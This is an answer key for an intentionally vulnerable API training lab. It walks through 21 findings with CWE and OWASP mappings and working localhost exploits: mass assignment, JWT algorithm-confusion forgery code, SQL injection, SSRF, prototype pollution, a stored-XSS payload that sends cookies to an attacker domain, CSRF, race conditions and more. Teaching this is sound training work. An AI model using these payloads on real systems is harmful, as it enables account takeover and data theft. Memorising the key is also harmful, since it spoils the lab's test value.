# APISEC-LAB — Solutions / Answer Key

**Don't open this until you've genuinely tried.** The value of this lab
is in the recon and the "aha" moment — spoiling that costs you more
than it saves you. If you're stuck on one specific area, try to find
just that section rather than reading top to bottom.

Reset the DB (`npm run seed`) before working through any exploit that
modifies data, so amounts/IDs match what's shown below.

---

## 1. Mass assignment on registration
**Endpoint:** `POST /api/auth/register`
**CWE:** CWE-915 (Improperly Controlled Modification of Object Attributes)
**OWASP API Top 10 2023:** API3 — Broken Object Property Level Authorization

The register handler spreads extra body fields into the insert. Send
`role` and `orgId` directly:
```bash
curl -X POST http://localhost:4000/api/auth/register -H "Content-Type: application/json" \
  -d '{"email":"x@evil.example","password":"Pass123!","fullName":"Eve","role":"org_admin","orgId":1}'
```
You're instantly an `org_admin` in someone else's org, no exploitation
chain required. This is your first move in the lab — it hands you a
privileged foothold in Org 1 with zero prior access.

---

## 2. BFLA — role self-escalation
**Endpoint:** `PATCH /api/users/:id/role`
**CWE:** CWE-862 (Missing Authorization)
**OWASP:** API5 — Broken Function Level Authorization

`requireAuth` is applied, `requireRole('org_admin', ...)` is not. Any
logged-in user, including a driver, can PATCH their own (or anyone's)
role:
```bash
curl -X PATCH http://localhost:4000/api/users/<your-id>/role \
  -H "Authorization: Bearer <token>" -H "Content-Type: application/json" \
  -d '{"role":"super_admin"}'
```

---

## 3. BOLA on trips and invoices
**Endpoints:** `GET /api/trips/:id`, `GET /api/invoices/:id`
**CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)
**OWASP:** API1 — Broken Object Level Authorization

Ownership (`orgId`) is never checked, only that you're authenticated.
Trip/invoice IDs are small sequential ints — walk them:
```bash
for i in $(seq 1 6); do curl -s http://localhost:4000/api/trips/$i -H "Authorization: Bearer <token>"; echo; done
```
Invoice `id=4` belongs to Org C ("Redline Trucking"), an org with no
UI path to it at all — pure ID enumeration is the only way in.

---

## 4. Excessive data exposure
**Endpoints:** `GET /api/users/me`, `GET /api/users/:id/public`
**CWE:** CWE-213 (Exposure of Sensitive Information Due to Incompatible Policy)
**OWASP:** API3 — Broken Object Property Level Authorization

`/me` returns the full DB row — `passwordHash`, `internalNotes`,
`isInternalTestAccount` — none of which the frontend displays but all
of which the JSON contains. `/api/users/:id/public` requires **no
auth** and still leaks `driverLicenseNumber` and `internalNotes`.

---

## 5. JWT algorithm confusion (RS256 → HS256)
**Endpoint:** any route behind `requireAuth`, e.g. `GET /api/users/me`
**CWE:** CWE-347 (Improper Verification of Cryptographic Signature)
**OWASP:** API2 — Broken Authentication

The v2 token verifier is hand-rolled (`utils/jwt.js`) and branches on
the attacker-controlled `alg` header. If `alg: HS256`, it HMACs using
the RSA **public** key (exposed at
`GET /api/auth/.well-known/jwt-public-key`) as the secret. Forge any
identity with zero credentials:
```js
const crypto = require('crypto');
const fetch = require('node-fetch');
(async () => {
  const publicKey = await (await fetch('http://localhost:4000/api/auth/.well-known/jwt-public-key')).text();
  const b64url = s => Buffer.from(s).toString('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
  const header = b64url(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
  const payload = b64url(JSON.stringify({ sub: 1, role: 'org_admin', orgId: 1 }));
  const signingInput = header + '.' + payload;
  const sig = crypto.createHmac('sha256', publicKey).update(signingInput).digest();
  console.log(signingInput + '.' + b64url(sig));
})();
```
Use the printed token as your bearer token — full account takeover as
user id 1 (Org A's owner), no login required.

*Why this matters beyond the lab:* modern `jsonwebtoken` (v9+) actually
blocks the "textbook" version of this attack via key-format detection.
This app reproduces the bug the way it survives in the real world —
hand-rolled JWT handling that never got a security review — which is
exactly what you should be checking for when you see custom JWT code
in a target instead of a vetted library call.

---

## 6. No token expiry / no revocation
**CWE:** CWE-613 (Insufficient Session Expiration)

v2 tokens carry no `exp` claim, and `/api/auth/logout` doesn't
invalidate anything server-side (there's no blacklist). A captured
token — via the stored XSS in #11, for example — is valid forever.

---

## 7. Weak password reset tokens, replayable
**Endpoints:** `POST /api/auth/reset-request`, `POST /api/auth/reset-confirm`
**CWE:** CWE-640 (Weak Password Recovery Mechanism) / CWE-330 (predictable token)

Token is `Math.random()` + timestamp (not `crypto.randomBytes`), and
is never marked used or invalidated on password change — the same
token can reset the password again later. `reset-request` returns the
token directly in the response (`debugToken`) so you don't need SMTP
access to exercise the flow in the lab.

---

## 8. SQL injection in the custom report builder
**Endpoint:** `GET /api/reports/custom?sortBy=...&filterField=...&filterValue=...`
**CWE:** CWE-89 (SQL Injection)
**OWASP:** API8 — Security Misconfiguration (root cause is unparameterized query construction)

`sortBy` and `filterField`/`filterValue` are string-concatenated into
raw SQL. Confirm injectability first:
```bash
curl "http://localhost:4000/api/reports/custom?sortBy=(SELECT+1)" -H "Authorization: Bearer <token>"
```
Then escalate to extraction via `filterField`/`filterValue` (SQLite,
UNION-based) or boolean/error-based techniques — the 500 handler
returns the raw SQL and DB error text, which speeds up payload
iteration considerably.

---

## 9. SSRF via webhook connectivity test
**Endpoint:** `POST /api/integrations/webhook-test`
**CWE:** CWE-918 (Server-Side Request Forgery)
**OWASP:** API7 — Server Side Request Forgery

No allowlist, no private-range blocking. The internal-only service
(`npm run internal`, bound to `127.0.0.1:7788`) is unreachable from
outside — but the FleetPilot server itself can reach it, and this
endpoint lets you make the server do that on your behalf:
```bash
curl -X POST http://localhost:4000/api/integrations/webhook-test \
  -H "Authorization: Bearer <token>" -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1:7788/secrets"}'
```

---

## 10. Prototype pollution in org settings
**Endpoint:** `PATCH /api/settings`
**CWE:** CWE-1321 (Improperly Controlled Modification of Object Prototype Attributes)

The hand-rolled `deepMerge()` in `routes/settings.js` never blocks
`__proto__`/`constructor`/`prototype` as keys:
```bash
curl -X PATCH http://localhost:4000/api/settings -H "Authorization: Bearer <org_admin token>" \
  -H "Content-Type: application/json" -d '{"__proto__":{"maintenanceBypass":true}}'
```
Then hit the completely unrelated `GET /api/system/status` — it reads
a loose truthy check on a fresh plain object and will now report the
bypass flag as set, demonstrating how far the blast radius of a single
prototype-pollution bug can travel through a codebase.

---

## 11. Stored XSS — support tickets → admin panel
**Entry point:** `POST /api/tickets` (or `POST /api/integrations/partner-sync`)
**Payoff:** `GET /admin/tickets`
**CWE:** CWE-79 (Stored XSS)

`views/tickets.ejs` renders `message` with EJS's unescaped `<%- %>`
tag. Submit a ticket with an HTML payload as any authenticated user,
then have any `org_admin` visit `/admin/tickets` — the payload
executes in the admin's browser, in the admin's session:
```bash
curl -X POST http://localhost:4000/api/tickets -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{"subject":"issue","message":"<script>fetch(\"https://your-collab-domain/steal?c=\"+document.cookie)</script>"}'
```
Combine with the CSRF issues below (#13) for a fuller attack chain —
in a real engagement you'd chain this into a session-cookie exfil,
then reuse the admin's session cookie directly against `/admin/*`.

The **unsafe API consumption** variant of this same bug is
`POST /api/integrations/partner-sync`: it writes an attacker-controlled
`driverNote` straight into the same `tickets` table with zero
validation, simulating a compromised/malicious upstream partner
feeding the same payload in through a completely different, "trusted"
channel. Same payoff, different entry point — worth noting as a
separate finding in a real report since it maps to a different OWASP
category (API10 — Unsafe Consumption of APIs) even though the sink is
identical.

---

## 12. File upload bypass — stored XSS via SVG
**Endpoint:** `POST /api/documents/upload`
**CWE:** CWE-434 (Unrestricted Upload of File with Dangerous Type)

`.svg` is in the allowed-extensions list (treated as "just an image
format"). SVG can carry `<script>`, and the file is served back with
no `X-Content-Type-Options: nosniff` header:
```bash
cat > /tmp/x.svg <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg">
<script>alert(document.domain)</script>
</svg>
EOF
curl -X POST http://localhost:4000/api/documents/upload -H "Authorization: Bearer <token>" -F "document=@/tmp/x.svg"
```
Navigate directly to the returned `path` in a browser — the script
executes because SVG served as `image/svg+xml` runs embedded script on
direct navigation, independent of the missing `nosniff` header (which
is a separate, additional misconfiguration worth noting on its own).

**IDOR bonus:** uploaded files are stored at predictable
`/uploads/<orgId>/<userId>/<filename>` paths with **no auth check** on
the static file server at all — you don't even need a valid session to
pull another user's uploaded documents if you can guess/enumerate the
org and user IDs.

---

## 13. CSRF on the legacy admin panel
**Endpoints:** `GET /admin/users/:id/promote`, `POST /admin/users/:id/delete`
**CWE:** CWE-352 (Cross-Site Request Forgery)

No CSRF token anywhere in the admin panel's session-cookie flow, and
the promote action is a **GET** — state-changing via a naked link or
`<img src>`. Build a minimal PoC page:
```html
<img src="http://localhost:4000/admin/users/2/promote" style="display:none">
```
Load this while logged into `/admin` as an org_admin in another tab —
the promote fires using the ambient session cookie. The delete action
is POST-only but still trivially CSRF-able via an auto-submitting
hidden form, since no token is checked there either.

Combine with #14 (permissive CORS) for a more realistic delivery
chain, and with #11 (stored XSS) as an alternative delivery mechanism
that doesn't even require getting the victim to a separate page.

---

## 14. Security misconfiguration grab-bag
**CWE:** CWE-16 (Configuration)

- **CORS**: `cors()` reflects any `Origin` with `credentials: true` —
  check `server.js`. Any external site can make credentialed requests.
- **No security headers**: no CSP, no `X-Frame-Options` (clickjacking
  on `/admin`), no `nosniff`.
- **Verbose errors**: unhandled exceptions return `err.stack` to the
  client (`server.js` error handler); the reports SQLi endpoint
  returns raw SQL and DB errors on failure.
- **Unauthenticated debug endpoint**: `GET /api/debug/env` dumps
  `process.env` with no auth check at all (compare to `/admin/debug`,
  which at least requires a session).
- **Hardcoded session secret**: `cookie-session` key is a string
  literal in `server.js`.
- **Exposed backup file**: `GET /backup/fleetpilot-config.bak.json` —
  a classic "forgot to delete it" recon find, not linked anywhere.

---

## 15. Improper inventory management — shadow v1 endpoint
**Endpoint:** `GET /api/v1/users/all`
**CWE:** CWE-1059 (Insufficient Technical Documentation) — commonly
mapped in practice to OWASP API9
**OWASP:** API9 — Improper Inventory Management

Never documented in `/api-docs`, never linked from the frontend, but
still live and completely unauthenticated — returns every user across
every org, including password hashes:
```bash
curl http://localhost:4000/api/v1/users/all
```
Found by noticing `POST /api/auth/v1/login` exists (a legitimate
documented-adjacent legacy path) and probing for siblings, or by
directory/endpoint fuzzing — this is exactly the kind of thing your
`api-fuzzer` tool with a decent wordlist should surface.

---

## 16. Business logic — coupon stacking
**Endpoint:** `POST /api/coupons/apply`
**CWE:** CWE-841 (Improper Enforcement of Behavioral Workflow)

`maxUses` exists on the coupon record but is never checked against
`coupon_redemptions`. Apply `PARTNER25` (25% wallet bonus) repeatedly:
```bash
for i in 1 2 3 4 5; do curl -s -X POST http://localhost:4000/api/coupons/apply \
  -H "Authorization: Bearer <token>" -H "Content-Type: application/json" -d '{"code":"PARTNER25"}'; done
```
Balance compounds every time.

---

## 17. Business logic — negative-quantity fuel order
**Endpoint:** `POST /api/fuel-orders`
**CWE:** CWE-20 (Improper Input Validation) / CWE-1284 (Improper Validation of Specified Quantity in Input)

No check that `quantityLiters > 0`. A negative order produces a
negative cost, which is *subtracted* from the balance — i.e. it adds
credit instead of charging:
```bash
curl -X POST http://localhost:4000/api/fuel-orders -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" -d '{"quantityLiters":-1000}'
```

---

## 18. Race condition — wallet redemption double-spend
**Endpoint:** `POST /api/wallet/redeem`
**CWE:** CWE-362 (Race Condition / TOCTOU)

Balance check and balance write are separate operations with a
simulated processing delay between them. Fire concurrent requests
exceeding the balance:
```bash
for i in 1 2 3 4 5; do curl -s -X POST http://localhost:4000/api/wallet/redeem \
  -H "Authorization: Bearer <token>" -H "Content-Type: application/json" -d '{"amount":200}' & done; wait
```
Against a $500 balance, all five $200 redemptions succeed — balance
goes to -$500.

---

## 19. Unrestricted resource consumption
**Endpoints:** `GET /api/trips/export/csv`, `GET /api/search/trips?pattern=`
**CWE:** CWE-770 (Allocation of Resources Without Limits)

- CSV export has no pagination or row cap.
- `search/trips` compiles the `pattern` query param directly into a
  `RegExp` with no length limit, no catastrophic-backtracking check,
  and no execution timeout — a classic ReDoS payload
  (`(a+)+$` style pattern against a long crafted input) can stall the
  single-threaded Node event loop for every user of the app, not just
  the attacker's own request.

---

## 20. Open redirect
**Endpoint:** `GET /auth/login?redirect=<url>`
**CWE:** CWE-601 (URL Redirection to Untrusted Site)

`redirect` is used with zero validation:
```
http://localhost:4000/auth/login?redirect=https://evil.example
```
Useful as a phishing-delivery primitive alongside the stored XSS and
CSRF findings — a link to the real `localhost:4000` domain that then
bounces the victim somewhere else.

---

## 21. Frontend: JWT in localStorage + client-side-only role gating
**File:** `public/app.js`
**CWE:** CWE-522 (Insufficiently Protected Credentials) for the storage
choice; the role gating isn't a CWE on its own (it's not broken *auth*,
it's broken *UX security theater*) but worth noting in a report as a
defense-in-depth gap.

The JWT is stored in `localStorage` (readable by any JS on the origin,
including an XSS payload — ties directly back to #11/#12) rather than
an `httpOnly` cookie. Separately, the "Admin Panel" nav link is shown
or hidden purely by decoding the JWT payload client-side with no
signature check — cosmetic only. The real enforcement (or lack of it)
lives entirely server-side, per #2 and #13.

---

## Suggested write-up practice

For each finding above, try writing:
- A one-line summary suitable for a bug bounty title
- Steps to reproduce (numbered, like a real report)
- Impact statement (what's the worst realistic outcome)
- A CVSS v3.1 vector string and score
- CWE + OWASP API Top 10 2023 category (some map to more than one —
  practice justifying the primary one you'd pick)

That's the actual skill this lab is for — finding the bug is step one,
communicating it clearly is the other half of the job.
